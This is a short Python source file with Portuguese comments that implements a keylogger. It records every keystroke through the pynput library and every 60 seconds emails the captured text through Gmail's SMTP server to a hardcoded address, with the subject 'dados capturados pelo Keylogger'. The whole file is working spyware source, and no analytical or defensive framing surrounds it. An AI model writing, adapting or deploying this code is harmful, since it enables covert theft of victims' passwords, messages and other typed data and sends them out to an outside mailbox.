from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer


log = ""


# Configurações do e-mail   
EMAIL_ORIGEM = "Meu-email@gmail.com"
EMAIL_DESTINO = "outro-email@gmail.com"

senha_email = "minha-senha do pass da google"

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['Subject'] = 'dados capturados pelo  Keylogger'
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO

        try:
            server = smtplib.SMTP('smtp.gmail.com', 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, senha_email)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print(f"Erro ao enviar e-mail: {e}")

        log = ""

    Timer(60, enviar_email).start()  # Envia e-mail a cada 60 segundos

def on_press(key):
    global log
    try:
        log+= key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.tab:
            log += "\t"
        elif key == keyboard.Key.backspace:
            log += "<"
        elif key == keyboard.Key.esc:
            log += " [ESC] "
        else:
            log += f" [{key}] "


with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()  # Inicia o envio de e-mails
    listener.join()


